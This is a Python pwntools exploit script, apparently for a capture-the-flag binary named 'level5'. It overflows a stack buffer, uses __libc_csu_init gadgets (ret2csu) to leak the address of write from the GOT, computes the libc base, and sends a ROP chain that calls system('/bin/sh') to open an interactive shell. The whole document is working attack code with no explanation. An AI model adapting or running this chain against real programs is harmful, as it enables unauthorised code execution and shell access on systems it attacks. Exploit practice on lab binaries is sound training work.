from pwn import *

context(os="linux", arch="amd64") 
p = process('./level5')
elf = ELF('./level5')
libc = elf.libc
#libc = ELF('./libc.so.6')
#libc = ELF('./csulibc.so')
#gdb.attach(p)

write_got = elf.got['write']
main_addr = 0x400566
rdi = 0x400623
ret = 0x400624
bss_base = elf.bss()
csu_front_addr = 0x400600
csu_end_addr = 0x40061A

def csu(rbx, rbp, r12, r13, r14, r15, last):
    payload = b'a' * 0x88
    payload += p64(csu_end_addr) + p64(rbx) + p64(rbp) + p64(r12) + p64(
        r13) + p64(r14) + p64(r15)
    payload += p64(csu_front_addr)
    payload += b'a' * 0x38
    payload += p64(last)
    p.send(payload)
    sleep(1)

p.recvuntil(b'Hello, World\n')
csu(0, 1, write_got, 8, write_got, 1, main_addr)

write_addr = u64(p.recv(8))
libcbase = write_addr - libc.symbols['write']
print(hex(write_addr))
print(hex(libc.symbols['write']))
print(hex(libcbase))

sys_addr = libcbase + libc.symbols["system"]
binsh = next(libc.search(b'/bin/sh\x00')) + libcbase

payload = b'a' * 0x88 + p64(ret) + p64(rdi) + p64(binsh) + p64(sys_addr)
p.send(payload)

p.interactive()